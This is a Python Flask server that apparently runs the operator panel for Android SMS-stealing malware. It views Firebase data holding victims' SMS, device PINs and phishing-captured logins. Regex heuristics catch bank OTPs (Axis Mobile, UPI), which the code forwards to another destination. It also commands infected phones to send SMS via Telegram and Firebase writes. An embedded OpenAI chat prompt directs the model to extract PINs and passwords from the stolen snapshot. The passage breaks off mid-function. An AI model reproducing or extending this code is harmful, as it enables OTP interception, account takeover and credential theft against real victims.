#!/usr/bin/env python3
"""
Unified web panel: serves the Firebase viewer UI, proxies Firebase RTDB SSE for live
updates, and optionally runs the Telegram → Firebase listener in a background thread.

The `POST /api/firebase/send-sms` endpoint pushes SMS via webhook (PUT
``…/clients/{id}/webhookEvent/sendSms``), Ultra Admin ``PATCH user_data/{id}``,
``PUT Verify_Device/{id}``, **`PATCH …/clients/{deviceId}.json`** (merge — GamePanel APK / PIN style),
or ``method`` selection in JSON.

Telegram → Firebase (``/api/telegram/start``): ``push_method`` accepts ``auto`` | ``webhook`` |
``user_data`` | ``verify_device`` | ``clients_merge``. ``auto`` prefers shallow-root hints
(clients-only → ``clients_merge``, etc.) like ``telegram_push_bot.infer_push_method``.

The `/api/firebase-stream` proxy reads Firebase's event stream in a background thread,
forwards each line immediately, sends periodic SSE `: ping` keepalives (interval from
`FIREBASE_SSE_KEEPALIVE_SEC`, default 1), and tears down the upstream HTTP request
when the browser disconnects so device message events are not stuck behind buffering.

Run from this directory:
  pip install -r requirements-panel.txt
  python panel_server.py

Open http://127.0.0.1:8765/

Firebase OTP forwarder listens to ``source_sms_paths`` (often two paths for ``test3``:
``messages/{id}`` and ``user_sms/{id}``). Optional ``FB_OTP_EXTRA_TRAILING_IDS`` adds hash
fragments; heuristics match ``<#>`` OTP lines without relying on hash alone.
A background poll (every ``FB_OTP_POLL_INTERVAL_SEC``, default 2s) re-reads recent children via
``orderBy``/``limitToLast`` so OTPs still forward if REST SSE does not deliver; set
``FB_OTP_POLL_INTERVAL_SEC=0`` to disable.

Optional AI chat (OpenAI): set ``OPENAI_API_KEY`` in the environment or ``.env`` (loaded via
``telegram_push_bot``). Optional: ``OPENAI_MODEL`` (default ``gpt-4o-mini``), ``OPENAI_SYSTEM_PROMPT``
(extra instructions). The panel UI sends ``firebase_context`` (loaded RTDB JSON) with each
chat request; the server instructs the model to use only that snapshot for device/PIN/etc.
Optional: ``OPENAI_MAX_FIREBASE_CONTEXT_CHARS`` (default 280000). The browser never sees the key.

The UI loads Firebase JSON as-is (GET …/.json). Multi-page “login capture” trees such as
``login.password``, ``login.{sessionId}`` with DOB/Name/Number, and ``page2`` / ``page4`` /
``page5`` keyed by the same session id are detected client-side (structure ``form_pages``) with
a Login section and full field list in device details — no extra server route is required.
"""

from __future__ import annotations

import asyncio
import functools
import json
import os
import queue
import re
import threading
import unicodedata
from urllib.parse import urlencode

from flask import Flask, Response, jsonify, request, send_file, stream_with_context

import telegram_push_bot as tpb

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))

# Prepended to every AI request when the panel sends Firebase JSON (authoritative for answers).
_FIREBASE_AI_SYSTEM = """You are operating inside the Ferb panel. The user has loaded Firebase Realtime Database JSON into this UI.

Rules:
- The section marked --- FIREBASE SNAPSHOT --- below is the ONLY authoritative source for device IDs, PINs, passwords, SMS, messages, online status, login/form fields, and any other stored fields. Search the JSON recursively (nested objects) for keys like pin, PIN, password, device, id, etc., as they actually appear.
- Answer the user's question using ONLY that snapshot. List specific device IDs, paths, or field values when relevant.
- If the snapshot is empty or missing information, say so clearly. Do not invent device IDs, PINs, or data.
- Do not reply with generic IT or database tutorials when the user is asking about their loaded Firebase data."""

app = Flask(__name__)

_telegram_loop: asyncio.AbstractEventLoop | None = None
_telegram_thread: threading.Thread | None = None
_telegram_client_holder: dict = {}
_telegram_error: str | None = None
_telegram_running = False
_telegram_config: dict = {}

# Firebase → Firebase OTP forwarder state
_fb_listen_thread: threading.Thread | None = None
_fb_listen_stop: threading.Event | None = None
_fb_listen_req_lock = threading.Lock()
_fb_listen_active_rs: list = []
_fb_listen_running = False
_fb_listen_error: str | None = None
_fb_listen_stats: dict = {
    "matched": 0,
    "forwarded": 0,
    "last_match_at": None,
    "last_body": None,
}

# Default trailing app-hash substrings (SMS Retriever); extend with env FB_OTP_EXTRA_TRAILING_IDS=comma,separated
_FB_OTP_TRAILING_IDS_DEFAULT = ("L6CGpfx80xG", "asasK/GTt2i", "rJfWdouY413")

# Heuristic OTP patterns when hash differs or Firebase stores body without trailing hash.
_FB_OTP_HEURISTIC_RE = re.compile(
    r"(?is)"
    r"(?:"
    r"<#\>\s*\d{3,10}\s+is\s+your\s+OTP\b"
    r"|"
    r"\b\d{4,8}\s+is\s+your\s+OTP\b"
    r"|"
    r"\bis\s+your\s+OTP\s+for\s+POP\s+UPI\b"
    r"|"
    r"\b\d{3,10}\s+is\s+the\s+OTP\s+for\s+Axis\s+Mobile\b"
    r")",
)


def _fb_otp_trailing_ids() -> tuple[str, ...]:
    extra = (os.environ.get("FB_OTP_EXTRA_TRAILING_IDS") or "").strip()
    if not extra:
        return _FB_OTP_TRAILING_IDS_DEFAULT
    parts = tuple(p.strip() for p in extra.split(",") if p.strip())
    return _FB_OTP_TRAILING_IDS_DEFAULT + parts


def _fb_normalize_sms_body(s: str) -> str:
    """Normalize Unicode so substring/hash/heuristic checks match real SMS payloads."""
    t = unicodedata.normalize("NFKC", s or "")
    for z in ("\u200b", "\u200c", "\u200d", "\ufeff"):
        t = t.replace(z, "")
    return t


def _rtdb_stream_url(base: str, auth: str, subpath: str) -> str:
    base = (base or "").rstrip("/")
    subpath = (subpath or "").strip().strip("/")
    path = f"/{subpath}.json" if subpath else "/.json"
    url = base + path
    q: dict[str, str] = {}
    if auth:
        q["auth"] = auth
    qs = urlencode(q) if q else ""
    return url + ("?" + qs if qs else "")


@app.route("/")
def index():
    return send_file(os.path.join(SCRIPT_DIR, "index (2).html"))


def _relay_firebase_sse_to_client(stream_url: str):
    """
    Read Firebase RTDB REST SSE in a thread and yield to the WSGI worker immediately.
    Emits periodic SSE comment keepalives so proxies and Werkzeug flush instead of
    batching, and closes the upstream request when the browser disconnects.
    """
    import requests

    line_q: queue.Queue[tuple[str, object]] = queue.Queue()
    stop = threading.Event()
    upstream: dict[str, object] = {}

    def reader() -> None:
        try:
            r = requests.get(
                stream_url,
                headers={"Accept": "text/event-stream"},
                stream=True,
                timeout=(30, None),
            )
            upstream["r"] = r
            try:
                if not r.ok:
                    line_q.put(
                        (
                            "err",
                            json.dumps(f"Firebase HTTP {r.status_code}"),
                        )
                    )
                    return
                for line in r.iter_lines(chunk_size=1, decode_unicode=False, delimiter=b"\n"):
                    if stop.is_set():
                        break
                    if line is not None:
                        line_q.put(("line", line.rstrip(b"\r") + b"\n"))
            finally:
                r.close()
                upstream.pop("r", None)
        except Exception as e:
            if not stop.is_set():
                line_q.put(("err", json.dumps(str(e))))
        finally:
            line_q.put(("done", None))

    th = threading.Thread(target=reader, name="firebase-sse-relay", daemon=True)
    th.start()

    keepalive_sec = float(os.environ.get("FIREBASE_SSE_KEEPALIVE_SEC", "1"))

    try:
        while True:
            try:
                kind, payload = line_q.get(timeout=keepalive_sec)
            except queue.Empty:
                # SSE comments keep the connection warm and encourage chunked transfer
                yield b": ping\n\n"
                continue
            if kind == "line":
                yield payload
            elif kind == "err":
                yield ("event: error\ndata: " + str(payload) + "\n\n").encode("utf-8")
                break
            elif kind == "done":
                break
    finally:
        stop.set()
        ur = upstream.get("r")
        if ur is not None:
            try:
                ur.close()
            except Exception:
                pass
        th.join(timeout=5)


@app.route("/api/firebase-stream")
def firebase_stream():
    """Proxy Firebase Realtime Database REST streaming (SSE) to the browser."""
    base = request.args.get("base", "").strip()
    auth = request.args.get("auth", "").strip()
    subpath = request.args.get("path", "").strip()
    if not base:
        return Response("missing base", status=400)

    stream_url = _rtdb_stream_url(base, auth, subpath)

    @stream_with_context
    def generate():
        yield from _relay_firebase_sse_to_client(stream_url)

    resp = Response(
        generate(),
        mimetype="text/event-stream",
        headers={
            "Cache-Control": "no-cache, no-transform",
            "Connection": "keep-alive",
            "X-Accel-Buffering": "no",
        },
    )
    resp.implicit_sequence_conversion = False
    try:
        resp.direct_passthrough = True
    except Exception:
        pass
    return resp


@app.route("/api/firebase/detect-structure", methods=["POST"])
def firebase_detect_structure():
    """
    Classify a loaded RTDB JSON snapshot (same rules as the panel UI detectStructure).
    Body: { "snapshot": { ... } } — typically the root object from GET …/.json
    """
    data = request.get_json(force=True, silent=True) or {}
    snap = data.get("snapshot")
    if not isinstance(snap, dict):
        return jsonify(ok=False, error="Expected JSON object `snapshot` (Firebase root)"), 400
    det = tpb.detect_rtdb_structure(snap)
    return jsonify(ok=True, detection=det)


def _telegram_worker() -> None:
    global _telegram_loop, _telegram_error, _telegram_running, _telegram_config
    _telegram_error = None
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    _telegram_loop = loop

    async def run() -> None:
        from telethon import TelegramClient, events

        api_id = os.environ.get("TELEGRAM_API_ID", "")
        api_hash = os.environ.get("TELEGRAM_API_HASH", "")
        if not api_id or not api_hash:
            raise RuntimeError("Set TELEGRAM_API_ID and TELEGRAM_API_HASH in .env")

        client = tpb.build_telegram_client()
        _telegram_client_holder["client"] = client
        await client.start()
        
        channel_id = _telegram_config.get("channel_id")
        tpb._log("Telegram connected. Channel", channel_id)

        @client.on(events.NewMessage(chats=channel_id))
        async def handler(event) -> None:
            firebase_url = _telegram_config.get("firebase_url")
            device_id = _telegram_config.get("device_id")
            firebase_auth = _telegram_config.get("firebase_auth")
            sim_slot = _telegram_config.get("sim_slot", 0)
            sms_to_format = _telegram_config.get("sms_to_format")
            push_method = _telegram_config.get("push_method", "auto")

            text = tpb.extract_plain_text_from_telegram_message(event.message)
            if not text.strip():
                tpb._log("[TELEGRAM RAW] skip — no text/caption (e.g. media-only). chat_id=", event.chat_id)
                return
            recipient, message = tpb.parse_channel_message(text)
            if recipient is None:
                tpb._log("[TELEGRAM RAW] chat_id=", event.chat_id, "len=", len(text))
                tpb._log("[PARSE] Skip – no matching template")
                return
            token_fast = tpb.is_token_sms_body(message)
            
            pm = (push_method or "auto").strip().lower()
            if pm not in ("auto", "webhook", "user_data", "verify_device", "clients_merge"):
                pm = "auto"
            if pm == "auto":
                pm = tpb.infer_push_method(firebase_url, firebase_auth or None)
            user_data_target: str | None = None
            if pm == "user_data":
                user_data_target = tpb.resolve_ultra_device_id(
                    firebase_url, firebase_auth or None, device_id
                )
            tpb._log(
                "[TELEGRAM] push_method=",
                pm,
                "| user_data_path=",
                device_id,
                "| user_data_target=",
                user_data_target if pm == "user_data" else None,
            )

            tpb._log(
                "[PARSE OUT]",
                "template=token" if token_fast else "template=other",
                "to=",
                tpb.normalize_sms_to_field(recipient),
                "len=",
                len(message),
                "from_sim=",
                int(sim_slot),
            )
            if not token_fast:
                tpb._log_text_block("[TELEGRAM RAW] full_text", text)
                tpb._log_text_block("[PARSE OUT] message_to_send", message)
            push_timeout = tpb._TOKEN_PUSH_TIMEOUT if token_fast else tpb._FIREBASE_PUSH_TIMEOUT
            loop = asyncio.get_running_loop()
            if pm == "user_data":
                ten = tpb.normalize_sms_to_field(recipient)
                fmt = tpb.resolve_sms_to_format(
                    sms_to_format,
                    firebase_url=firebase_url,
                    device_id=device_id,
                    firebase_auth=firebase_auth or None,
                )
                phone_str = tpb.format_sms_to_for_firebase(ten, fmt)
                sim_u = 0 if int(sim_slot) <= 0 else 1
                push_fn = functools.partial(
                    tpb.push_via_user_data_command,
                    device_id,
                    phone_str,
                    message,
                    firebase_url=firebase_url,
                    firebase_auth=firebase_auth or None,
                    sim_slot=sim_u,
                    target_device_id=user_data_target,
                )
            elif pm == "verify_device":
                push_fn = functools.partial(
                    tpb.push_via_verify_device,
                    device_id,
                    recipient,
                    message,
                    firebase_url=firebase_url,
                    firebase_auth=firebase_auth or None,
                )
            elif pm == "clients_merge":
                push_fn = functools.partial(
                    tpb.push_via_clients_merge,
                    recipient,
                    message,
                    firebase_url=firebase_url,
                    device_id=device_id,
                    firebase_auth=firebase_auth or None,
                    sim_slot=int(sim_slot),
                    sms_to_format=sms_to_format,
                )
            else:
                push_fn = functools.partial(
                    tpb.push_to_device,
                    recipient,
                    message,
                    firebase_url=firebase_url,
                    device_id=device_id,
                    firebase_auth=firebase_auth or None,
                    sim_slot=int(sim_slot),
                    sms_to_format=sms_to_format,
                    timeout=push_timeout,
                )
            await loop.run_in_executor(tpb._executor, push_fn)

        await client.run_until_disconnected()

    try:
        _telegram_running = True
        loop.run_until_complete(run())
    except Exception as e:
        _telegram_error = str(e)
        tpb._log("[TELEGRAM THREAD ERROR]", type(e).__name__, str(e))
    finally:
        _telegram_running = False
        _telegram_client_holder.clear()
        _telegram_loop = None


def _fb_pick_body(value: object, body_keys: list[str]) -> str | None:
    """Pull the SMS text out of an RTDB record.

    Prefer the longest non-empty string among keys listed in ``body_keys``. Keys match
    case-insensitively (Firebase may use ``Msg`` vs ``msg``). Some trees fill ``title``
    first while the full OTP lives in ``content`` / ``message``.

    Also walks nested dicts/lists (some APKs store the text under ``data`` / ``payload``
    or similar) so OTP lines are not missed when the SSE event carries a subtree.
    """
    allowed = {str(k).lower() for k in body_keys}
    max_depth = 14

    def walk(node: object, depth: int) -> list[str]:
        if depth > max_depth:
            return []
        if isinstance(node, str):
            s = node.strip()
            return [s] if s else []
        if isinstance(node, list):
            out: list[str] = []
            for it in node[:80]:
                out.extend(walk(it, depth + 1))
            return out
        if not isinstance(node, dict):
            return []
        found: list[str] = []
        for dk, dv in node.items():
            if str(dk).lower() in allowed and isinstance(dv, str) and dv.strip():
                found.append(dv.strip())
        for dk, dv in node.items():
            if isinstance(dv, (dict, list)):
                found.extend(walk(dv, depth + 1))
        return found

    if isinstance(value, str):
        return value.strip() or None
    candidates = walk(value, 0)
    if not candidates:
        return None
    return max(candidates, key=len)


def _fb_otp_match(body: str) -> bool:
    if not isinstance(body, str) or not body:
        return False
    norm = _fb_normalize_sms_body(body)
    if any(tid in norm for tid in _fb_otp_trailing_ids()):
        return True
    return bool(_FB_OTP_HEURISTIC_RE.search(norm))


def _fb_forward_if_otp(
    *,
    key: str | None,
    value: object,
    body_keys: list[str],
    stream_label: str,
    forward_lock: threading.Lock,
    forwarded_bodies: set[str],
    dest_url: str,
    dest_auth: str,
    dest_device_id: str,
    dest_phone: str,
    resolved_push_method: str,
    sim_slot: int,
    sms_to_format: str | None,
) -> None:
    """If ``value`` contains an OTP SMS body, forward once (deduped by ``forwarded_bodies``)."""
    import datetime

    body = _fb_pick_body(value, body_keys)
    if not body:
        return
    if not _fb_otp_match(body):
        return
    _fb_listen_stats["matched"] = int(_fb_listen_stats.get("matched", 0)) + 1
    _fb_listen_stats["last_match_at"] = datetime.datetime.utcnow().isoformat() + "Z"
    _fb_listen_stats["last_body"] = body[:500]
    with forward_lock:
        if body in forwarded_bodies:
            tpb._log("[FB-OTP] match already forwarded — skip dup. key=", key, "label=", stream_label)
            return
        forwarded_bodies.add(body)
    tpb._log("[FB-OTP] match key=", key, "label=", stream_label, "len=", len(body))

    def _do_forward() -> None:
        try:
            ok = _fb_listen_forward(
                body,
                dest_url=dest_url,
                dest_auth=dest_auth,
                dest_device_id=dest_device_id,
                dest_phone=dest_phone,
                push_method=resolved_push_method,
                sim_slot=sim_slot,
                sms_to_format=sms_to_format,
            )
            if ok:
                _fb_listen_stats["forwarded"] = int(_fb_listen_stats.get("forwarded", 0)) + 1
                tpb._log("[FB-OTP] forwarded ok")
            else:
                tpb._log("[FB-OTP] forward returned False")
        except Exception as e:
            tpb._log("[FB-OTP] forward error:", type(e).__name__, str(e))

    threading.Thread(target=_do_forward, daemon=True, name="fb-otp-forward").start()


def _infer_push_method_like_panel(firebase_url: str, firebase_auth: str | None) -> str:
    """
    Match panel manual-send behavior:
    - test3 -> user_data
    - B/B_nested -> verify_device
    - devices_sms_entries -> sendsms
    - default -> webhook
    """
    import requests

    base = (firebase_url or "").rstrip("/")
    if not base:
        return "webhook"
    url = base + "/.json"
    if firebase_auth:
        from urllib.parse import quote as _q

        url += "?auth=" + _q(firebase_auth, safe="")
    try:
        r = requests.get(url, timeout=20)
        if not r.ok:
            tpb._log("[FB-OTP] infer-like-panel root GET HTTP", r.status_code, "-> webhook")
            return "webhook"
        snap = r.json()
    except Exception as e:
        tpb._log("[FB-OTP] infer-like-panel failed:", type(e).__name__, str(e), "-> webhook")
        return "webhook"

    det = tpb.detect_rtdb_structure(snap)
    st = str(det.get("structureType") or "").strip()
    if st == "test3":
        return "user_data"
    if st in ("B", "B_nested"):
        return "verify_device"
    if st == "devices_sms_entries":
        return "sendsms"
    if st == "A" and not det.get("messagesKey"):
        return "clients_merge"
    return "webhook"


def _mask_phone_for_log(s: object) -> str:
    """Same masking as panel-side maskPhoneForLog so MANUAL-SEND vs FB-OTP-SEND match."""
    try:
        st = str(s if s is not None else "")
        if len(st) <= 4:
            return "XXXX"
        return st[:6] + "XXXX"
    except Exception:
        return "XXXX"


def _mask_payload_for_log(p: object) -> object:
    if not isinstance(p, dict):
        return p
    out = dict(p)
    for k in ("to", "Number", "phoneNumber", "phone_number", "to_number"):
        if k in out and out[k] is not None:
            out[k] = _mask_phone_for_log(out[k])
    for k in ("message", "Body", "sms", "SMS", "messageText"):
        if k in out and out[k] is not None:
            out[k] = "<msg " + str(len(str(out[k]))) + " chars>"
    return out


def _fb_log_send(phase: str, **fields: object) -> None:
    """Structured log line that mirrors the panel-side MANUAL-SEND format."""
    record: dict[str, object] = {"phase": phase}
    record.update(fields)
    if "payload_sample" in record:
        record["payload_sample"] = _mask_payload_for_log(record["payload_sample"])
    if "to" in record:
        record["to_masked"] = _mask_phone_for_log(record.pop("to"))
    try:
        rendered = json.dumps(record, ensure_ascii=False, default=str)
    except Exception:
        rendered = repr(record)
    tpb._log("[FB-OTP-SEND]", rendered)


def _push_via_sendsms(
    *,
    dest_url: str,
    dest_auth: str,
    dest_device_id: str,
    dest_phone: str,
    body: str,
    sim_slot: int,
    sms_to_format: str | None,
) -> bool:
    """Match panel manual sendsms/{deviceId} write for devices_sms_entries."""
    import requests
    from urllib.parse import quote

    ten = tpb.normalize_sms_to_field(dest_phone)
    fmt = tpb.resolve_sms_to_format(
        sms_to_format,
        firebase_url=dest_url,
        device_id=dest_device_id,
        firebase_auth=dest_auth or None,
    )
    to_field = tpb.format_sms_to_for_firebase(ten, fmt)
    from_sim = max(1, int(sim_slot))

    path = "sendsms/" + quote((dest_device_id or "").strip(), safe="")
    full_no_auth = (dest_url or "").rstrip("/") + "/" + path + ".json"
    url = full_no_auth
    if dest_auth:
        url += "?auth=" + quote(dest_auth, safe="")
    payload = {"from": str(from_sim), "to": to_field, "sms": body}

    _fb_log_send(
        "request",
        method="sendsms",
        via="PUT direct to Firebase",
        dest_url=dest_url,
        path=path,
        full_url_no_auth=full_no_auth,
        device_id=dest_device_id,
        to_masked=_mask_phone_for_log(to_field),
        message_len=len(body or ""),
        sim_slot=str(from_sim),
        sim_type="str",
        to_format=fmt,
        auth_present=bool(dest_auth),
        payload_keys=list(payload.keys()),
        payload_sample=payload,
    )
    try:
        r = requests.put(url, json=payload, timeout=20)
    except Exception as e:
        _fb_log_send("response", method="sendsms", error=type(e).__name__ + ": " + str(e))
        return False
    _fb_log_send(
        "response",
        method="sendsms",
        http_status=r.status_code,
        ok=bool(r.ok),
        response_text=(r.text or "")[:300],
    )
    if r.ok:
        return True
    tpb._log("[FB-OTP] sendsms push HTTP", r.status_code, r.text[:300])
    return False


def _fb_listen_forward(
    body: str,
    *,
    dest_url: str,
    dest_auth: str,
    dest_device_id: str,
    dest_phone: str,
    push_method: str,
    sim_slot: int,
    sms_to_format: str | None,
) -> bool:
    """Push the matched OTP body to the destination Firebase device, mirroring _telegram_worker."""
    pm = (push_method or "auto").strip().lower()
    if pm not in ("auto", "webhook", "user_data", "verify_device", "sendsms", "clients_merge"):
        pm = "auto"
    if pm == "auto":
        pm = _infer_push_method_like_panel(dest_url, dest_auth or None)

    tpb._log("[FB-OTP] forward push_method=", pm, "device=", dest_device_id, "to=", dest_phone, "len=", len(body))

    if pm == "user_data":
        path_key = (dest_device_id or "").strip()
        listener_id = tpb.resolve_ultra_device_id(dest_url, dest_auth or None, path_key)
        ten = tpb.normalize_sms_to_field(dest_phone)
        fmt = tpb.resolve_sms_to_format(
            sms_to_format,
            firebase_url=dest_url,
            device_id=path_key,
            firebase_auth=dest_auth or None,
        )
        phone_str = tpb.format_sms_to_for_firebase(ten, fmt)
        sim_u = 0 if int(sim_slot) <= 0 else 1
        ud_path = "user_data/" + listener_id
        ud_payload = {
            "command": "send message",
            "targetDeviceId": listener_id,
            "phoneNumber": phone_str,
            "messageText": body,
            "simSlot": str(sim_u),
        }
        _fb_log_send(
            "request",
            method="user_data",
            via="PATCH user_data/{listenerId}",
            dest_url=dest_url,
            path=ud_path,
            full_url_no_auth=(dest_url or "").rstrip("/") + "/" + ud_path + ".json",
            device_id=path_key,
            listener_id=listener_id,
            composite_device_id=dest_device_id,
            to_masked=_mask_phone_for_log(phone_str),
            message_len=len(body or ""),
            sim_slot=sim_u,
            sim_type=type(sim_u).__name__,
            to_format=fmt,
            auth_present=bool(dest_auth),
            payload_keys=list(ud_payload.keys()),
            payload_sample=ud_payload,
        )
        ok = bool(
            tpb.push_via_user_data_command(
                path_key,
                phone_str,
                body,
                firebase_url=dest_url,
                firebase_auth=dest_auth or None,
                sim_slot=sim_u,
                target_device_id=listener_id,
            )
        )
        _fb_log_send("response", method="user_data", ok=ok)
        return ok
    if pm == "verify_device":
        from urllib.parse import urlparse

        try:
            u = urlparse((dest_url or "").strip())
            root_url = f"{u.scheme}://{u.netloc}" if (u.scheme and u.netloc) else (dest_url or "").rstrip("/")
        except Exception:
            root_url = (dest_url or "").rstrip("/")
        ten = tpb.normalize_sms_to_field(dest_phone)
        vd_path = "Verify_Device/" + str(dest_device_id)
        vd_payload = {"Number": ten, "Body": body, "Status": "Yes"}
        _fb_log_send(
            "request",
            method="verify_device",
            via="PUT direct to Firebase",
            dest_url=root_url,
            path=vd_path,
            full_url_no_auth=root_url.rstrip("/") + "/" + vd_path + ".json",
            device_id=dest_device_id,
            to_masked=_mask_phone_for_log(ten),
            message_len=len(body or ""),
            sim_slot=None,
            sim_type=None,
            to_format="digits10",
            auth_present=bool(dest_auth),
            payload_keys=list(vd_payload.keys()),
            payload_sample=vd_payload,
        )
        ok = bool(
            tpb.push_via_verify_device(
                dest_device_id,
                dest_phone,
                body,
                firebase_url=dest_url,
                firebase_auth=dest_auth or None,
            )
        )
        _fb_log_send("response", method="verify_device", ok=ok)
        return ok
    if pm == "sendsms":
        return _push_via_sendsms(
            dest_url=dest_url,
            dest_auth=dest_auth,
            dest_device_id=dest_device_id,
            dest_phone=dest_phone,
            body=body,
            sim_slot=sim_slot,
            sms_to_format=sms_to_format,
        )
    if pm == "clients_merge":
        ten_cm = tpb.normalize_sms_to_field(dest_phone)
        fmt_cm = tpb.resolve_sms_to_format(
            sms_to_format,
            firebase_url=dest_url,
            device_id=dest_device_id,
            firebase_auth=dest_auth or None,
        )
        to_field_cm = tpb.format_sms_to_for_firebase(ten_cm, fmt_cm)
        cm_path = "clients/" + str(dest_device_id)
        cm_payload = tpb.webhook_send_sms_payload(
            sim_slot=int(sim_slot), to_field=to_field_cm, message=body
        )
        _fb_log_send(
            "request",
            method="clients_merge",
            via="PATCH clients/{deviceId}",
            dest_url=dest_url,
            path=cm_path,
            full_url_no_auth=(dest_url or "").rstrip("/") + "/" + cm_path + ".json",
            device_id=dest_device_id,
            to_masked=_mask_phone_for_log(to_field_cm),
            message_len=len(body or ""),
            sim_slot=int(sim_slot),
            sim_type="int",
            to_format=fmt_cm,
            auth_present=bool(dest_auth),
            payload_keys=list(cm_payload.keys()),
            payload_sample=cm_payload,
        )
        ok_cm = bool(
            tpb.push_via_clients_merge(
                dest_phone,
                body,
                firebase_url=dest_url,
                device_id=dest_device_id,
                firebase_auth=dest_auth or None,
                sim_slot=int(sim_slot),
                sms_to_format=sms_to_format,
            )
        )
        _fb_log_send("response", method="clients_merge", ok=ok_cm)
        return ok_cm
    # webhook (default — matches panel manual `clients/{id}/webhookEvent/sendSms`)
    ten_w = tpb.normalize_sms_to_field(dest_phone)
    fmt_w = tpb.resolve_sms_to_format(
        sms_to_format,
        firebase_url=dest_url,
        device_id=dest_device_id,
        firebase_auth=dest_auth or None,
    )
    to_field_w = tpb.format_sms_to_for_firebase(ten_w, fmt_w)
    wh_path = "clients/" + str(dest_device_id) + "/webhookEvent/sendSms"
    wh_payload = tpb.webhook_send_sms_payload(
        sim_slot=int(sim_slot), to_field=to_field_w, message=body
    )
    _fb_log_send(
        "request",
        method="webhook",
        via="PUT direct to Firebase",
        dest_url=dest_url,
        path=wh_path,
        full_url_no_auth=(dest_url or "").rstrip("/") + "/" + wh_path + ".json",
        device_id=dest_device_id,
        to_masked=_mask_phone_for_log(to_field_w),
        message_len=len(body or ""),
        sim_slot=int(sim_slot),
        sim_type="int",
        to_format=fmt_w,
        auth_present=bool(dest_auth),
        payload_keys=list(wh_payload.keys()),
        payload_sample=wh_payload,
    )
    ok_w = bool(
        tpb.push_to_device(
            dest_phone,
            body,
            firebase_url=dest_url,
            device_id=dest_device_id,
            firebase_auth=dest_auth or None,
            sim_slot=int(sim_slot),
            sms_to_format=sms_to_format,
        )
    )
    _fb_log_send("response", method="webhook", ok=ok_w)
    return ok_w


def _fb_poll_recent_sms_loop(
    *,
    base: str,
    source_auth: str,
    paths: list[str],
    body_keys: list[str],
    dest_url: str,
    dest_auth: str,
    dest_device_id: str,
    dest_phone: str,
    resolved_push_method: str,
    sim_slot: int,
    sms_to_format: str | None,
    stop: threading.Event,
    forward_lock: threading.Lock,
    forwarded_bodies: set[str],
) -> None:
    """HTTP poll recent children (``orderBy`` + ``limitToLast``) so OTPs are caught when SSE fails.

    Set ``FB_OTP_POLL_INTERVAL_SEC=0`` to disable. ``FB_OTP_POLL_LAST`` (default 40) caps how many
    recent message nodes are compared each cycle.
    """
    from urllib.parse import quote

    import requests

    interval = float(os.environ.get("FB_OTP_POLL_INTERVAL_SEC", "2.0"))
    if interval <= 0:
        tpb._log("[FB-OTP] poll disabled (FB_OTP_POLL_INTERVAL_SEC<=0)")
        return

    nlast = max(5, min(100, int(os.environ.get("FB_OTP_POLL_LAST", "40"))))
    snap: dict[str, dict[str, str]] = {p: {} for p in paths}
    boot: dict[str, bool] = {p: False for p in paths}
    seen_shallow: dict[str, set[str]] = {p: set() for p in paths}

    def _get_json(url: str, params: dict) -> object | None:
        try:
            r = requests.get(url, params=params, timeout=35)
            if r.ok:
                return r.json()
        except Exception as e:
            tpb._log("[FB-OTP] poll HTTP", type(e).__name__, str(e))
        return None

    tpb._log("[FB-OTP] poll worker start interval=", interval, "limitToLast=", nlast, "paths=", len(paths))

    while not stop.is_set():
        if stop.wait(timeout=interval):
            break
        for sub in paths:
            if stop.is_set():
                break
            sub = sub.strip().strip("/")
            url = f"{base.rstrip('/')}/{sub}.json"
            params: dict = {"orderBy": '"$key"', "limitToLast": nlast}
            if source_auth:
                from urllib.parse import quote as _q

                params["auth"] = _q(source_auth, safe="")
            chunk = _get_json(url, params)
            if isinstance(chunk, dict):
                is_boot = not boot[sub]
                for mk, val in chunk.items():
                    if val is None:
                        continue
                    if isinstance(val, str):
                        b = val.strip() or None
                    else:
                        b = _fb_pick_body(val, body_keys)
                    if not b:
                        continue
                    if is_boot:
                        snap[sub][str(mk)] = b
                        continue
                    prev = snap[sub].get(str(mk))
                    if prev == b:
                        continue
                    snap[sub][str(mk)] = b
                    _fb_forward_if_otp(
                        key=str(mk),
                        value=val,
                        body_keys=body_keys,
                        stream_label="poll:" + sub,
                        forward_lock=forward_lock,
                        forwarded_bodies=forwarded_bodies,
                        dest_url=dest_url,
                        dest_auth=dest_auth,
                        dest_device_id=dest_device_id,
                        dest_phone=dest_phone,
                        resolved_push_method=resolved_push_method,
                        sim_slot=sim_slot,
                        sms_to_format=sms_to_format,
                    )
                boot[sub] = True
                continue

            # Fallback: shallow keys (new Push IDs only)
            sp: dict = {"shallow": "true"}
            if source_auth:
                from urllib.parse import quote as _q2

                sp["auth"] = _q2(source_auth, safe="")
            shallow = _get_json(url, sp)
            if not isinstance(shallow, dict):
                continue
            keys = {str(k) for k in shallow}
            if not boot[sub]:
                seen_shallow[sub] |= keys
                boot[sub] = True
                continue
            # Ordered path may have bootstrapped first; seed shallow sets so we do not treat every
            # existing key as "new" the first time shallow runs.
            if not seen_shallow[sub]:
                seen_shallow[sub] |= keys
                continue
            for nk in keys - seen_shallow[sub]:
                seen_shallow[sub].add(nk)
                cu = f"{base.rstrip('/')}/{sub}/{quote(nk, safe='')}.json"
                cp: dict = {}
                if source_auth:
                    from urllib.parse import quote as _q3

                    cp["auth"] = _q3(source_auth, safe="")
                val = _get_json(cu, cp)
                if val is None:
                    continue
                _fb_forward_if_otp(
                    key=nk,
                    value=val,
                    body_keys=body_keys,
                    stream_label="poll-shallow:" + sub,
                    forward_lock=forward_lock,
                    forwarded_bodies=forwarded_bodies,
                    dest_url=dest_url,
                    dest_auth=dest_auth,
                    dest_device_id=dest_device_id,
                    dest_phone=dest_phone,
                    resolved_push_method=resolved_push_method,
                    sim_slot=sim_slot,
                    sms_to_format=sms_to_format,
                )
            seen_shallow[sub] |= keys

    tpb._log("[FB-OTP] poll worker exit")


def _fb_listen_one_sse_path(
    *,
    base: str,
    sub_path: str,
    stream_label: str,
    source_auth: str,
    body_keys: list[str],
    dest_url: str,
    dest_auth: str,
    dest_device_id: str,
    dest_phone: str,
    resolved_push_method: str,
    sim_slot: int,
    sms_to_format: str | None,
    stop: threading.Event,
    forward_lock: threading.Lock,
    forwarded_bodies: set[str],
) -> None:
    """One Firebase RTDB SSE connection; ``stream_label`` is for logs only."""
    import time

    import requests

    body_key_lower = {str(k).lower() for k in body_keys}

    sub = (sub_path or "").strip().strip("/")
    sse_url = f"{base}/{sub}.json?print=event-stream" if sub else f"{base}/.json?print=event-stream"
    if source_auth:
        from urllib.parse import quote as _q

